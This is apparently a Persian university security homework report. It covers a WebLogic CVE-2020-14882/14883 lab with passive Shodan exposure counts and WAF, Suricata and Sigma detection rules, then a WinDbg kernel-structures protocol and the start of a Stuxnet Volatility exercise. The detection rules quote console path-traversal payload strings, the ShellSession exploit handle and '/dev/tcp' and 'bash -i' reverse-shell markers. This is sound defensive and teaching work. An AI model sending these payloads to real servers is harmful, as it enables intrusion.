جست‌وجوها در `shodan.io` در تاریخ ۲۰۲۶-۱۱-۰۱ (حدود ۱۶:۰۵ UTC) و **صرفاً به‌صورت مشاهده و تحلیل آماری** انجام شد. هیچ اسکن، اتصال یا تعامل فعالی با هیچ میزبان واقعی صورت نگرفت. صفحه‌های نتیجه به‌صورت محلی آرشیو شده‌اند.

نکته‌ی روش‌شناختی: در حالت بدون حساب کاربری، Shodan اجازه‌ی استفاده از **فیلترها** (`product:`, `http.title:` …) را نمی‌دهد («Error: Please log in to use search filters») و سهمیه‌ی جست‌وجوی بی‌نام هم محدود است («Search usage limit reached»). بنابراین دو کوئری متنی ساده اجرا شد.

### ۶.۲ نتایج

| کوئری | تعداد نتایج | پورت‌های برتر | کشورهای برتر |
|---|---|---|---|
| `weblogic` (متنی، دامنه‌ی گسترده) | **۳۳۷٫۶۸۷** | 443: ۱٫۰۸۴ · 80: ۱٫۰۲۹ · **7001: ۴۴۱** · 8200: ۳۸۶ · 9002: ۲۳۴ | آمریکا ۶۲٫۱۱۲ · چین ۶۰٫۹۵۴ · آلمان ۱۷٫۳۵۹ · سنگاپور ۱۷٫۳۰۷ · ژاپن ۱۷٫۲۵۷ |
| `Oracle WebLogic` (دقیق‌تر) | **۹۶۳** | **7001: ۴۲** · 443: ۳۹ · 8080: ۳۷ · 80: ۱۵ · 2082: ۵ | چین ۳۶۱ · آمریکا ۱۷۰ · آلمان ۹۷ · سنگاپور ۶۳ · انگلیس ۳۶ |

در کوئری `weblogic` محصولات شناسایی‌شده شامل «WebLogic httpd» (۷۰۵) و «WebLogic applications server» (۳۰۵) است؛ در کوئری دوم «Oracle WebLogic Server» (۶) و «Oracle XML DB» (۸). سازمان‌های میزبان غالب در هر دو کوئری، ارائه‌دهندگان ابری هستند (Huawei Cloud، Linode، Alibaba Cloud، Amazon) — یعنی بخش بزرگی از مواجهه روی زیرساخت ابری و shared است، نه سرورهای فیزیکی سازمان‌ها.

### ۶.۳ چه شاهدی به‌دست می‌دهد و چه چیزی نمی‌دهد

- **می‌دهد:** برآوردی از «سطح مواجهه‌ی اینترنت‌محور» با خانواده‌ی محصول آسیب‌پذیر، پراکندگی جغرافیایی، و اینکه پورت ۷۰۰۱ (کنسول مدیریت) در اینترنت عمومی قابل مشاهده است — دقیقاً همان سطح حمله‌ای که در این تمرین مورد بهره‌برداری قرار گرفت. شمار ۴۲ نتیجه با پورت ۷۰۰۱ در کوئری دوم، کاندیدای منطقی برای بررسی نسخه است.
- **نمی‌دهد:** قطعیت درباره‌ی آسیب‌پذیری. banner می‌تواند کهنه، جعلی یا مربوط به نسخه‌ی patch‌شده با banner قدیمی باشد؛ نسخه‌ی دقیق و وضعیت patch از دور قابل تأیید نیست. در همین صفحه‌ی نتایج، چند میزبان با برچسب **honeypot** دیده می‌شوند و محتوای banner‌ها تکراری/غیرواقعی است — یعنی حتی شمارش نتایج هم آمیخته با آلودگی است. همچنین فیلترهای دقیق (مثل `http.html:"WebLogic Server Version"`) بدون حساب کاربری در دسترس نیست، پس تفکیک نسخه‌های آسیب‌دیده از کل نتایج انجام‌شدنی نبود.
- **قاعده‌ی اخلاقی رعایت‌شده:** هیچ‌یک از IPهای مشاهده‌شده در این گزارش بازتولید یا هدف قرار نگرفته‌اند؛ در متن گزارش حتی از ذکر IP خودداری شده است.

## ۷. طراحی سازوکار شناسایی

هدف: تشخیص تلاش برای زنجیره‌ی CVE-2020-14882 + CVE-2020-14883 در سه لایه (شبکه، میزبان، برنامه) و همچنین تشخیص «اثر» پس از موفقیت (شل معکوس).

### ۷.۱ لایه‌ی برنامه/وب — امضای مسیر

ویژگی قطعی حمله، الگوی traversal دوبار کدگذاری‌شده در مسیر کنسول است:

```text
/console/css/%252e%252e%252fconsole.portal
/console/css/..%2fconsole.portal
/console/css/%2e%2e%2fconsole.portal
```

قاعده‌ی WAF (ModSecurity، نمونه‌ی قابل تنظیم):

```apache
SecRule REQUEST_URI "@rx /console/(css|images|i18n)/(%25|%)?2e(%25|%)?2e" \
  "id:1001488,phase:1,deny,status:403,log,msg:'CVE-2020-14882 WebLogic console traversal'"
```

قاعده‌ی Suricata/Zeek (شبکه):

```text
alert http any any -> any any (msg:"CVE-2020-14882 WebLogic console path traversal";
  flow:to_server,established; http.uri; content:"/console/"; nocase;
  pcre:"/\/(css|images|i18n)\/(%25|%)?2e(%25|%)?2e/i";
  classtype:web-application-attack; sid:202014882; rev:1;)
```

قاعده‌ی Sigma روی لاگ دسترسی وب‌سرور (برای محیط‌هایی که WAF ندارند):

```yaml
title: WebLogic Console Path Traversal (CVE-2020-14882) Attempt
id: 3f1c9a54-1488-4b2e-9d21-0a7c5e148820
status: experimental
logsource:
  category: webserver
detection:
  selection_path:
    cs-uri-stem|contains:
      - '/console/css/%252e%252e'
      - '/console/css/..%2f'
      - '/console/css/%2e%2e%2f'
  selection_handle:
    cs-uri-query|contains:
      - 'com.tangosol.coherence.mvel2.sh.ShellSession'
      - 'FileSystemXmlApplicationContext'
  condition: selection_path or selection_handle
level: critical
falsepositives:
  - اسکنرهای آسیب‌پذیری مجاز در بازه‌ی تست
```

### ۷.۲ لایه‌ی میزبان — تشخیص اثر

اگر مرحله‌ی قبل دور زده شود، دو نشانه‌ی میزبان قابل اتکاست:

1. **فرزند غیرمنتظره برای پردازش Java**: `weblogic`/`java` که `/bin/bash -c` یا `/bin/sh -c` اجرا می‌کند.
2. **الگوی شل معکوس**: وجود `/dev/tcp/` در `CommandLine`، یا اتصال خروجی از کاربر `oracle` به پورت بالا.

```yaml
title: Linux Reverse Shell via /dev/tcp Spawned by Application Server
id: 8f2b1488-6a11-4c33-b7d0-14882ab0c001
logsource:
  category: process_creation
  product: linux
detection:
  selection_parent:
    ParentImage|endswith: '/java'
  selection_cmd:
    CommandLine|contains:
      - '/dev/tcp/'
      - 'bash -i'
  condition: selection_parent and selection_cmd
level: high
```

و قاعده‌ی auditd برای ثبت `execve` فرزندان سرویس (با هدف نگه‌داشت شواهد، نه فقط هشدار):

```bash
-a always,exit -F arch=b64 -S execve -F uid=1000 -k weblogic_exec
```

### ۷.۳ لایه‌ی پیشگیری و کاهش مواجهه

| اقدام | اثر |
|---|---|
| وصله‌ی CPU اکتبر ۲۰۲۰ (یا بالاتر) | حذف کامل زنجیره؛ تنها اقدام قطعی |
| مسدودسازی دسترسی اینترنت به پورت کنسول (۷۰۰۱) و قرار دادن آن پشت VPN/ACL | کاهش شدید سطح حمله؛ در آمار Shodan همین پورت بیشترین مواجهه را داشت |
| غیرفعال‌کردن کنسول مدیریت روی سرورهای تولیدی که به آن نیاز ندارند | حذف سطح حمله‌ی کلاس Console |
| اجرای سرویس با کاربر بدون دسترسی نوشتن به پوشه‌ی `security/` و `autodeploy` | کاهش امکان پایداری و سرقت اعتبارنامه |
| WAF با قواعد بخش ۷.۱ + مانیتورینگ لاگ وب‌سرور | شناسایی تلاش‌ها حتی در نسخه‌های وصله‌شده (اسکن فعال) |
| تله/Canary روی مسیر `/console/css/` | شناسایی فعالِ اسکنرها با نرخ خطای پایین |

### ۷.۴ اعتبارسنجی خودِ سازوکار شناسایی

قاعده‌ها با ترافیک واقعیِ همین آزمایش آزموده شدند: درخواست‌های موفق حاوی `/console/css/%252e%252e%252f` و همچنین `ShellSession` در query string بودند؛ هر دو شرط در سطح URL و query قابل مشاهده‌اند. برای اجرای دقیق در محیط سازمانی، قاعده‌ی WAF باید در حالت `DetectionOnly` به مدت یک هفته اجرا و نرخ خطای مثبت آن (اسکنرهای مجاز، پنل‌های قدیمی) اندازه‌گیری شود؛ سپس به حالت مسدودسازی منتقل گردد.
# تمرین سوم: بررسی ساختارهای پردازش و ترد در ویندوز با WinDbg

<div class="statusbox">

**وضعیت: اجرا نشده است.** این بخش یک **پروتکل کامل و اجراپذیر** به‌همراه تحلیل فنی هر پرسش است. دلیل اجرا نشدن: این محیط یک ماشین لینوکس است و kernel debugging با WinDbg به دو ماشین ویندوز (هدف + دیباگر) و اتصال دیباگ نیاز دارد. بنابراین:
- دستورها و مسیر اجرا دقیق و آماده‌اند؛
- هر خروجی دستور با برچسب **«خروجی مورد انتظار»** آمده و **هیچ** PID، آدرس یا مقدار فیلدی به‌عنوان مشاهده‌ی واقعی ساخته نشده است؛
- در پایان هر بخش، چک‌لیست مدرک (اسکرین‌شات) آمده تا پس از اجرا تکمیل شود.

</div>

## بخش ۰. آماده‌سازی دو ماشین و اتصال دیباگر

### ۰.۱ توپولوژی

| نقش | سیستم‌عامل | حافظه | شبکه |
|---|---|---|---|
| **Target** (ماشین هدف) | Windows 10/11 x64 (یا Windows Server 2019/2022) | ۳–۴ GB | شبکه‌ی ایزوله، IP ثابت e.g. `10.10.10.20` |
| **Debugger** (میزبان WinDbg) | Windows 10/11 x64 + Windows SDK (فقط «Debugging Tools for Windows») | ۳–۴ GB | همان شبکه‌ی ایزوله، `10.10.10.10` |

شبکه‌ی ایزوله = شبکه‌ی داخلی بدون NAT/اینترنت (در virt-manager: شبکه‌ی libvirt از نوع *isolated*؛ در VirtualBox: *Internal Network*؛ در QEMU: `-netdev socket`/tap داخلی).

### ۰.۲ فعال‌سازی kernel debugging روی Target

```cmd
bcdedit /debug on
bcdedit /dbgsettings net hostip:10.10.10.10 port:50000 key:1.2.3.4
shutdown /r /t 0
```

- `hostip` آدرس ماشین **دیباگر** است؛
- `key` یک کلید دلخواه با نقطه‌گذاری‌شده است؛
- پورت ۵۰۰۰۰ روی ماشین دیباگر باید در فایروال باز باشد: `netsh advfirewall firewall add rule name="kdnet" dir=in action=allow protocol=UDP localport=50000`.

### ۰.۳ اتصال از Debugger

```cmd
windbg -k net:port=50000,key=1.2.3.4
```

داخل WinDbg:

```text
.sympath srv*C:\symbols*https://msdl.microsoft.com/download/symbols
.reload /f
vertarget
```

**خروجی مورد انتظار (شکل، نه مقدار):**

```text
Windows 10 Kernel Version 22621 MP (4 procs) Free x64
Product: WinNt, suite: TerminalServer SingleUserTS
Kernel base = 0xfffff800`xxxxxxxx  PsLoadedModuleList = 0xfffff800`xxxxxxxx
```

> اگر ویندوز هدف ۱۱ باشد و VBS/HVCI فعال باشد، برای مشاهده‌ی `_EPROCESS` کامل و بایت‌های کد، `bcdedit /set hypervisorlaunchtype off` و غیرفعال‌کردن Memory Integrity لازم است (در گزارش به‌عنوان «اثر HVCI بر دیباگ» ذکر شود).

**☐ مدرک:** اسکرین‌شات پنجره WinDbg پس از `vertarget` + اسکرین‌شات `bcdedit /enum {current}` در Target.

### ۰.۴ نقص در برنامه‌ی داده‌شده

صورت تمرین می‌گوید برنامه PID و TID را در `C:\Users\Public\process_info.txt` ذخیره می‌کند، اما `rev.c` فقط `printf` می‌کند و هیچ نوشتنی در فایل ندارد. این دو پیامد دارد:

1. گام ۲ (مقایسه‌ی `UniqueProcessId` با PID فایل متنی) بدون فایل، قابل انجام نیست؛
2. گام ۶ (ردیابی مسیر `WriteFile`) هیچ فراخوانی `WriteFile` برای ردیابی ندارد — چون برنامه اصلاً `WriteFile` صدا نمی‌زند.

بنابراین نسخه‌ی اصلاح‌شده در فایل `report/rev_hw1.c` آمده (منطق Heap/Event دست‌نخورده، فقط نوشتن فایل اضافه شده). ساخت:

```cmd
cl rev_hw1.c /Fe:rev_hw1.exe
:: یا روی لینوکس:
x86_64-w64-mingw32-gcc rev_hw1.c -o rev_hw1.exe
```

اجرا در Target و بررسی فایل:

```cmd
C:\Users\Public\rev_hw1.exe
type C:\Users\Public\process_info.txt
```

**خروجی مورد انتظار:**

```text
PID: 4380
TID: 5128
```

> **وضعیت کامپایل:** این فایل در محیط گزارش کامپایل نشد (نه MSVC و نه MinGW-w64 روی این ماشین لینوکس نصب نیست)؛ سازگاری آن با APIهای استاندارد Win32 بررسی شده، اما اولین کامپایل باید روی ماشین ویندوز انجام و هر خطای آن گزارش شود.

> **☐ مدرک:** اسکرین‌شات `type` فایل + خروجی کنسول برنامه.

## بخش ۱. استخراج فهرست پردازش‌ها

```text
!process 0 0
!process 0 7                    // با جزئیات بیشتر (Vad, threads, token)
!for_each_process "dt nt!_EPROCESS @#Process UniqueProcessId ImageFileName"
```

روش دستی (برای توضیح «روش استخراج» در گزارش):

```text
dt nt!_EPROCESS ActiveProcessLinks           // گرفتن offset واقعی فیلد
dt nt!_EPROCESS
```

سپس پیمایش `LIST_ENTRY` دوسویه از `nt!PsActiveProcessHead`؛ آدرس `_EPROCESS` از رابطه‌ی زیر به‌دست می‌آید (offset از خروجی بالا خوانده می‌شود، نه حدس زده شود):

```text
EPROCESS_addr = ActiveProcessLinks_addr - offset(ActiveProcessLinks)
```

**پاسخ فنی پرسش:** `!process 0 0` لیست را از `PsActiveProcessHead` (لیست `_LIST_ENTRY` در `_EPROCESS.ActiveProcessLinks`) می‌خواند؛ به همین دلیل **پروسه‌های unlink‌شده توسط rootkit در این خروجی دیده نمی‌شوند** — تفاوت آن با `!process 0 1` یا روش اسکن pool.

**خروجی مورد انتظار (شکل):**

```text
PROCESS ffff8880`12345678
    SessionId: none  Cid: 0abc    Peb: 00000000`00000000  ParentCid: 0000
    DirBase: 00000000`00000000  ObjectTable: ...
    Image: System
...
PROCESS ffff8880`87654321
    SessionId: 1  Cid: 111c    Peb: 000000ab`12340000  ParentCid: 1110
    Image: rev_hw1.exe
```

**☐ مدرک:** اسکرین‌شات خروجی کامل `!process 0 0` + یک ردیف که `rev_hw1.exe` و PID آن دیده می‌شود.

## بخش ۲. ساختار `_EPROCESS`

```text
!process 0 0 rev_hw1.exe
dt nt!_EPROCESS <EPROCESS_addr>
dt nt!_EPROCESS <EPROCESS_addr> UniqueProcessId InheritedFromUniqueProcessId ActiveProcessLinks ImageFileName Pcb.DirectoryTableBase VadRoot ObjectTable Token Protection
```

| فیلد | معنا | مدرک مورد انتظار |
|---|---|---|
| `UniqueProcessId` | PID واقعی در کرنل (`HANDLE`) | باید **مساوی** PID داخل `process_info.txt` باشد |
| `InheritedFromUniqueProcessId` | PPID | والد باید `explorer.exe`/`cmd.exe` باشد، نه یک پروسه‌ی سیستمی نامرتبط |
| `ActiveProcessLinks` | گره لیست پیوندی همه‌ی پروسه‌ها | آدرس این فیلد مبنای پیمایش دستی است |
| `ImageFileName[15]` | نام تصویر (۱۵ بایت) | `rev_hw1.exe` |
| `Pcb.DirectoryTableBase` | مقدار CR3 این پروسه (فیزیکی) | پایه‌ی ترجمه‌ی آدرس فضای کاربر |
| `VadRoot` | ریشه‌ی درخت VAD (نقشه‌ی حافظه) | با `!vad` تفسیر می‌شود |
| `ObjectTable` | جدول handleهای پروسه | — |

**پاسخ فنی:** آدرس `_EPROCESS` یک **آدرس مجازی در فضای کرنل** است؛ این ناحیه در جدول صفحه‌ی *همه‌ی* پروسه‌ها map شده است، بنابراین یک آدرس واحد برای همه‌ی پروسه‌ها معنا دارد. این تفاوت بنیادی با آدرس‌های فضای کاربر است که فقط در contexto همان پروسه معتبرند.

**☐ مدرک:** اسکرین‌شات `dt nt!_EPROCESS` (بخش فیلدهای بالا) + کنار هم گذاشتن مقدار `UniqueProcessId` و PID فایل متنی.

## بخش ۳. فضای آدرس پردازش

```text
.process /r /p <EPROCESS_addr>      // سوئیچ به context پروسه (نیازمند /r /p)
!peb
!vad
lm m rev_hw1
!pte <user_va>                      // مثلا آدرس ImageBaseAddress از !peb
!vtop <DirectoryTableBase> <user_va>
!db <physical_addr>
```

**تفکیک سه فضا:**

| مفهوم | چیست | در این تمرین کجا دیده می‌شود |
|---|---|---|
| **آدرس مجازی فضای کاربر** | آدرسی که برنامه می‌بیند (مثل `ImageBaseAddress` از `!peb`)، معتبر فقط در contexto همان پروسه | خروجی `!peb`، base ماژول، محدوده‌های `!vad` |
| **آدرس مجازی کرنل** | ناحیه‌ی مشترک سیستمی؛ آدرس `_EPROCESS`, `_KTHREAD`, PTEها اینجا هستند | `!process`, `dt nt!_EPROCESS`, `!pte` |
| **آدرس فیزیکی** | آدرس واقعی در RAM؛ از `!pte`/`!vtop` به‌دست می‌آید | `!vtop` خروجی `PFN`, `!db` روی PA |

سازوکار ترجمه: `CR3` (که در `_EPROCESS.Pcb.DirectoryTableBase` ذخیره است) به جدول صفحه‌ی همان پروسه اشاره می‌کند؛ `!pte` مسیر `PML4E → PDPTE → PDE → PTE → offset` را نشان می‌دهد و `!vtop` همان ترجمه را با محاسبه‌ی فیزیکی انجام می‌دهد.

> **دقت فنی لازم برای گزارش:** «یک CR3 ثابت برای هر پروسه» ساده‌سازی است. ویندوز مدرن برای هر پروسه یک **کپی** از ساختارهای صفحه‌ی کرنل دارد (per-process page-table copies، برای پشتیبانی از KVA Shadow از ویندوز ۱۰ نسخه ۱۸۰۹ / Server 2019) تا mitigations مثل KVA shadow کار کنند. این جمله باید در گزارش بیاید تا تحلیل با واقعیت بیلدهای جدید هم‌خوان باشد.

**پاسخ پرسش «کدام بخش از اطلاعات مشاهده‌شده به فضای کاربر و کدام به کرنل مربوط است؟»**

- فضای کاربر: `!peb`، base ماژول، VADها، محتوای code/data خود برنامه.
- کرنل: `_EPROCESS`، `_KTHREAD`، `!vad` (ساختار کرنلی توصیف‌کننده‌ی فضای کاربر)، PTEها و PFNها.

**☐ مدرک:** اسکرین‌شات `!peb` (خط `ImageBaseAddress`)، `!vad` (۳ ردیف اول)، `!pte` روی همان آدرس و `!vtop`.

## بخش ۴. فیلد `Protection`

```text
dt nt!_EPROCESS <addr> Protection
dt nt!_PS_PROTECTION
dx -r2 ((nt!_EPROCESS*)<addr>)->Protection
```

ساختار (bitfield، در بیلدهای x64):

```text
_PS_PROTECTION
  +0x000 Level   : UChar
  +0x000 Type    : Pos 0, 3 Bits
  +0x000 Audit   : Pos 3, 1 Bit
  +0x000 Signer  : Pos 4, 4 Bits
```

| مقدار `Type` | معنا |
|---|---|
| 0 | `PsProtectedTypeNone` — پروسه‌ی محافظت‌نشده (مقدار مورد انتظار برای `rev_hw1.exe`) |
| 1 | `PsProtectedTypeProtectedLight` — PPL |
| 2 | `PsProtectedTypeProtected` — PP (Protected Process) |

`Signer` نشان می‌دهد چه سطحی از امضا اجازه‌ی این سطح حفاظت را دارد (`WinTcb`, `Windows`, `Lsa`, `Antimalware`, `WinSystem` و …).

**تحلیل مفهومی (پاسخ پرسش):**

- `_EPROCESS.Protection` سازوکار **Protected Process** است: حتی یک پروسه با `SeDebugPrivilege` و درخواست `PROCESS_ALL_ACCESS` نمی‌تواند handle کامل بگیرد؛ کرنل دسترسی را به `PROCESS_QUERY_LIMITED_INFORMATION` محدود می‌کند. به همین دلیل ابزارهای امنیتی (LSASS به‌عنوان PPL با signer `Lsa`) در برابر dump شدن مقاوم می‌شوند.
- برای فعال‌سازی حفاظت، علاوه بر `Protection`، فیلدهای `SignatureLevel` و `SectionSignatureLevel` هم باید مقدار معتبر داشته باشند (این‌ها در `_EPROCESS` جدا از `Protection` هستند).
- فیلد از **Windows 8.1** به بعد وجود دارد؛ در نسخه‌های قدیمی‌تر معادل آن نیست و تحلیل باید این محدودیت را ذکر کند.
- تفاوت PP و PPL: PP (نوع ۲) اجازه‌ی بارگذاری DLL غیرمایکروسافتی نمی‌دهد و سخت‌گیرانه‌تر است؛ PPL (نوع ۱) مجموعه‌ی محدودتری از دسترسی‌ها را می‌بندد و برای سرویس‌های امنیتی متداول‌تر است.

**☐ مدرک:** اسکرین‌شات `dt nt!_PS_PROTECTION` + خروجی `Protection` برای `rev_hw1.exe` (انتظار: `Type: 0`, `Signer: 0`) + یک نمونه‌ی PPL برای مقایسه (`lsass.exe`).

## بخش ۵. اولویت ترد

```text
!thread <KTHREAD_addr>
dt nt!_KTHREAD <KTHREAD_addr> Priority BasePriority PriorityDecrement PriorityBoost
dt nt!_KPROCESS <EPROCESS_addr> PriorityClass
!running -it
```

### پاسخ پرسش «تفاوت اولویت ترد با اولویت پایه پردازش»

- هر **ترد** اولویت اجرایی خودش را دارد (۰ تا ۳۱). زمان‌بند ویندوز بر اساس اولویت **ترد** تصمیم می‌گیرد، نه پردازش.
- **اولویت پایه پردازش** (`_KPROCESS.PriorityClass`) فقط **بازه‌ی مجاز** اولویت تردهای آن پردازش را تعیین می‌کند:

| اولویت نسبی (Win32) | Idle | Below Normal | Normal | Above Normal | High | Realtime |
|---|---|---|---|---|---|---|
| `IDLE` (−۱۵) | ۱ | ۱ | ۱ | ۱ | ۱ | ۱۶ |
| `LOWEST` (−۲) | ۲ | ۴ | ۶ | ۸ | ۱۱ | ۲۲ |
| `BELOW_NORMAL` (−۱) | ۳ | ۵ | ۷ | ۹ | ۱۲ | ۲۳ |
| `NORMAL` (۰) | ۴ | ۶ | ۸ | ۱۰ | ۱۳ | ۲۴ |
| `ABOVE_NORMAL` (+۱) | ۵ | ۷ | ۹ | ۱۱ | ۱۴ | ۲۵ |
| `HIGHEST` (+۲) | ۶ | ۸ | ۱۰ | ۱۲ | ۱۵ | ۲۶ |
| `TIME_CRITICAL` (+۱۵) | ۱۵ | ۱۵ | ۱۵ | ۱۵ | ۱۵ | ۳۱ |

ردیف `NORMAL` همان **اولویت پایه‌ی** کلاس است (۴، ۶، ۸، ۱۰، ۱۳، ۲۴).

این اعداد، مقادیر **مستندشده‌ی پیش‌فرض** مایکروسافت هستند؛ مقدار واقعی هر ترد باید از `_KTHREAD.Priority`/`BasePriority` در همان بیلد خوانده شود. نکته‌ی عملی: `THREAD_PRIORITY_NORMAL` مقدار نسبی صفر است، یعنی اولویت ترد برابر اولویت پایه‌ی کلاس می‌شود؛ و برای رسیدن به بازه‌ی Realtime، علاوه بر `SetThreadPriority` باید `PriorityClass` پردازش هم `REALTIME_PRIORITY_CLASS` شود (نیازمند `SeIncreaseBasePriorityPrivilege`؛ در عمل دسترسی ادمین).

### اولویت نسبی WinAPI و تأثیرش بر اولویت نهایی

| ثابت Win32 | مقدار نسبی | اولویت حاصل |
|---|---|---|
| `THREAD_PRIORITY_IDLE` | −۱۵ | ۱ (و در Realtime: ۱۶) |
| `THREAD_PRIORITY_LOWEST` | −۲ | پایه − ۲ |
| `THREAD_PRIORITY_BELOW_NORMAL` | −۱ | پایه − ۱ |
| `THREAD_PRIORITY_NORMAL` | ۰ | برابر اولویت پایه‌ی کلاس |
| `THREAD_PRIORITY_ABOVE_NORMAL` | +۱ | پایه + ۱ |
| `THREAD_PRIORITY_HIGHEST` | +۲ | پایه + ۲ |
| `THREAD_PRIORITY_TIME_CRITICAL` | +۱۵ | ۱۵ (و در Realtime: ۳۱) |

نکته: مقدار نسبی +۱۵ در یک پردازش Normal، ترد را به ۱۵ می‌برد (نه ۳۱)؛ برای رسیدن به بازه‌ی Realtime، باید `PriorityClass` پردازش هم تغییر کند.

### اثر افزایش اولویت

- **زمان‌بندی:** تردهای با اولویت بالاتر در صف `Ready` همیشه قبل از تردهای پایین‌تر اجرا می‌شوند؛ یک ترد Real-time می‌تواند تردهای عادی را عملاً گرسنه (starvation) نگه دارد.
- **سهم CPU:** زمان‌بند ویندوز round-robin در هر سطح اولویت است؛ با بالا رفتن یک ترد، سهم آن از CPU زیاد می‌شود و تأخیر اجرای بقیه بیشتر.
- **توزیع بین هسته‌ها:** افزایش بیش‌ازحد اولویت، بار را روی هسته‌ی در حال اجرا متمرکز می‌کند و بهره‌وری کلی پایین می‌آید.
- **boost پویا:** ویندوز خودش `PriorityBoost` می‌دهد (پایان I/O، ورود به foreground، آزاد شدن mutex). `_KTHREAD.PriorityBoost` همین مقدار موقت است؛ `!_thread` مقدار مؤثر `Priority` را نشان می‌دهد.

**آزمایش پیشنهادی برای گزارش:** تغییر برنامه به `SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_TIME_CRITICAL)` و مقایسه‌ی `Priority`/`BasePriority` قبل و بعد؛ در کنارش درصد CPU در Task Manager.

**☐ مدرک:** اسکرین‌شات `!thread` و `dt nt!_KTHREAD` (سه فیلد اولویت) قبل و بعد از تغییر + `dt nt!_KPROCESS` برای `PriorityClass`.

## بخش ۶. ردیابی مسیر `WriteFile`

```text
bp nt!NtWriteFile
g
kb
ln
uf /c nt!NtWriteFile
wt
```

برای محدود کردن به پروسه‌ی هدف (جلوگیری از توقف‌های پی‌درپی سیستمی):

```text
!process 0 0 rev_hw1.exe            // گرفتن آدرس EPROCESS
bp /p <EPROCESS_addr> nt!NtWriteFile
```

یا با فیلتر دستی روی `CurrentProcess` (offset را از `dt nt!_EPROCESS UniqueProcessId` بخوانید؛ `0x2e8` فقط نمونه است):

```text
bp nt!NtWriteFile ".if (poi(@$proc + 0x2e8) != 0x1b2c) {gc}"
```

**مسیر مورد انتظار فراخوانی (نمونه‌ی شکلی):**

```text
kernel32!WriteFile
kernelbase!WriteFile
ntdll!NtWriteFile
nt!KiSystemCall64 / nt!KiSystemServiceCopyEnd      <- عبور از مرز user/kernel
nt!NtWriteFile
nt!IopSynchronousServiceTail
nt!IopfCallDriver
NTFS!NtfsFsdWrite
NTFS!NtfsCommonWrite
```

**پاسخ صریح پرسش امتیازی:**

> `WriteFile` **یک system call نیست**. `WriteFile` یک تابع Win32 در `kernel32.dll` است که به `kernelbase!WriteFile` و سپس `ntdll!NtWriteFile` فراخوانی می‌شود. تنها `NtWriteFile` (و خانواده‌ی `ZwWriteFile`) System Call واقعی است که با دستور `syscall` (در x64؛ در x86 با `int 2Eh`/`sysenter`) از طریق جدول SSDT به `nt!NtWriteFile` می‌رسد. بنابراین زنجیره‌ی واقعی «سه لایه» است: **Win32 API → Native API (`ntdll`) → Syscall → Kernel routine → I/O manager → File system driver**.

نکته‌ی نسخه‌ای: در ویندوزهای با VBS/HVCI، مسیر ورود به کرنل از `KiSystemCall64Shadow` می‌گذرد و جدول SSDT در حافظه‌ی محافظت‌شده است؛ در گزارش باید به‌عنوان «وابسته به بیلد و تنظیمات امنیتی» ذکر شود، نه واقعیت مطلق.

**☐ مدرک:** اسکرین‌شات `bp` + توقف روی `NtWriteFile` + خروجی `kb` با حداقل سه فریم user-mode و سه فریم kernel-mode + خروجی `uf /c nt!NtWriteFile` (بخش ابتدایی).

## بخش ۷. جدول مستندسازی نهایی

| زیرسؤال | دستور(ها) | آنچه مستقیماً مشاهده شد | آنچه از ساختار/مستندات استنتاج شد | مدرک لازم |
|---|---|---|---|---|
| ۱. فهرست پردازش‌ها | `!process 0 0`، `!for_each_process` | «پس از اجرا تکمیل شود» | لیست از `PsActiveProcessHead`/`ActiveProcessLinks` خوانده می‌شود؛ پروسه‌های unlink‌شده دیده نمی‌شوند | اسکرین‌شات + ردیف `rev_hw1.exe` |
| ۲. `_EPROCESS` | `!process 0 0 rev_hw1.exe`، `dt nt!_EPROCESS …` | «پس از اجرا تکمیل شود» | آدرس `_EPROCESS` یک VA کرنلی مشترک است؛ `UniqueProcessId` همان PID فایل است | اسکرین‌شات + تطبیق PID |
| ۳. فضای آدرس | `.process /r /p`، `!peb`، `!vad`، `!pte`، `!vtop` | «پس از اجرا تکمیل شود» | CR3/DirectoryTableBase مبنای ترجمه؛ VA کاربر ≠ PA ≠ VA کرنل | اسکرین‌شات چهار دستور |
| ۴. `Protection` | `dt nt!_EPROCESS … Protection`، `dt nt!_PS_PROTECTION` | «پس از اجرا تکمیل شود» | مقدار ۰ = بدون حفاظت؛ PP/PPL با `Type`/`Signer` کد می‌شوند؛ از Win8.1 | اسکرین‌شات + مقایسه با `lsass.exe` |
| ۵. اولویت ترد | `!thread`، `dt nt!_KTHREAD`، `dt nt!_KPROCESS` | «پس از اجرا تکمیل شود» | `PriorityClass` بازه را تعیین می‌کند؛ Win32 مقدار نسبی می‌دهد | اسکرین‌شات قبل/بعد تغییر |
| ۶. مسیر `WriteFile` | `bp nt!NtWriteFile`، `kb`، `uf`، `wt` | «پس از اجرا تکمیل شود» | `WriteFile` syscall نیست؛ `NtWriteFile` است | اسکرین‌شات `kb` و `uf` |

## منابع

- Microsoft Learn — *Debugging Tools for Windows*: `!process`، `!thread`، `!vad`، `!pte`، `!vtop`، `.process`، `bp`/`ba`، `wt` — `https://learn.microsoft.com/windows-hardware/drivers/debugger/`
- Microsoft Learn — *Setting Up Kernel-Mode Debugging over a Network Cable Manually* — `bcdedit /dbgsettings net`
- Russinovich, Solomon, Ionescu — *Windows Internals*, 7th ed., Part 1, فصل ۳ «Processes» و Part 2، «Memory management» و VAD و page tables
- Microsoft Learn — *Protected Process Light (PPL)*، *Scheduling Priorities*، `_PS_PROTECTION`، `SetThreadPriority`، `PriorityClass`
- توجه: `_EPROCESS` و `_KTHREAD` **مستندسازی رسمی عمومی ندارند**؛ منبع معتبر در این تمرین، نمادهای Debugging Tools (`dt nt!_...`) برای همان بیلد است و باید همین نکته در گزارش ذکر شود.
# تمرین امتیازی: فارنزیک حافظه‌ی یک سامانه‌ی آلوده به Stuxnet با Volatility

<div class="statusbox">

**وضعیت: اجرا نشده است.** فایل دامپ حافظه (`.vmem`) که صورت تمرین گفته «در اختیار شما قرار می‌گیرد»، در پوشه‌ی تمرین موجود نیست (`ls` روی پوشه فقط `HW1.pdf`، `GRAPH_..._.pdf` و `rev.c` را نشان می‌دهد). بنابراین این بخش به‌صورت **پروتکل اجرایی کامل + معیارهای تشخیص** نوشته شده است؛ هیچ IOC یا خروجی‌ای در این گزارش به‌عنوان «مشاهده‌شده» ثبت نشده است.

**قاعده‌ی ایمنی (از صورت تمرین):** هیچ فایل اجرایی استخراج‌شده از دامپ نباید اجرا شود؛ همه‌ی تحلیل‌ها استاتیک و در محیط ایزوله و بدون اینترنت انجام می‌شود. این قاعده در تمام مراحل پایین رعایت شده است.

</div>

## ۱. شناسایی پروفایل سیستم‌عامل

دامپ‌های مرجع Stuxnet معمولاً از ویندوز XP (32-bit) گرفته شده‌اند. با Volatility 3:

```bash
pip install --user volatility3
vol -f stuxnet.vmem windows.info
```

